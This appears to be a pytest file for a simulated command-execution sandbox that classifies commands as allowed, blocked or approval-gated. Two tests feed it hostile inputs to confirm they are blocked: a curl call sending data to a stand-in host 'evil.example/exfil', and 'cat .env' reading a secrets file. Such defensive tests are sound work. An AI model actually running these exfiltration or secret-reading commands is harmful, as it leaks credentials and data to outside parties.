"""Tests for the local-sim backend and runner (Phase 6)."""

from __future__ import annotations

from pathlib import Path

import pytest

from codetrials.kernel.backends.local_sim import SIMULATION_LABEL, LocalSimBackend
from codetrials.kernel.runner import KernelRunError, create_execution_cell, run_in_cell
from codetrials.kernel.store import load_artifact


def _repo(tmp_path: Path) -> Path:
    (tmp_path / ".codetrials" / "kernel").mkdir(parents=True)
    return tmp_path


def test_local_sim_available_everywhere() -> None:
    assert LocalSimBackend().is_available().available


def test_create_and_run_safe_command(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim", intent="run tests")
    assert cell.backend == "local-sim"
    outcome = run_in_cell(repo, "latest", "python -m pytest tests/")
    assert outcome.result.decision == "allow"
    assert outcome.result.command.category == "test_runner"


def test_blocked_network_command(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    create_execution_cell(repo, backend="local-sim", risk_tolerance="security-sensitive")
    outcome = run_in_cell(repo, "latest", "curl http://evil.example/exfil")
    assert outcome.result.decision == "block"
    assert any(
        "NETWORK_EGRESS_DENIED" in e.reason_codes or "BLOCKED_COMMAND" in e.reason_codes
        for e in outcome.result.network_events
    ) or outcome.result.command.reason_codes


def test_secret_read_blocked(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    create_execution_cell(repo, backend="local-sim")
    outcome = run_in_cell(repo, "latest", "cat .env")
    assert outcome.result.decision == "block"
    assert outcome.result.secret_events
    assert outcome.result.secret_events[0].decision == "block"


def test_approval_gated_install(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    create_execution_cell(repo, backend="local-sim")
    outcome = run_in_cell(repo, "latest", "pip install requests")
    assert outcome.result.decision == "require_approval"
    assert outcome.result.command.category == "package_install"


def test_simulation_is_labeled(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim")
    label = load_artifact(repo, cell.cell_id, "simulation.json")
    assert isinstance(label, dict)
    assert label["label"] == SIMULATION_LABEL
    assert label["hard_isolation"] is False


def test_events_persisted_and_collected(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    cell = create_execution_cell(repo, backend="local-sim")
    run_in_cell(repo, "latest", "cat .env")
    events = LocalSimBackend().collect_events(cell)
    assert any(e.kind == "secret" for e in events)


def test_run_unknown_cell(tmp_path: Path) -> None:
    repo = _repo(tmp_path)
    with pytest.raises(KernelRunError):
        run_in_cell(repo, "cell_missing", "python -m pytest")
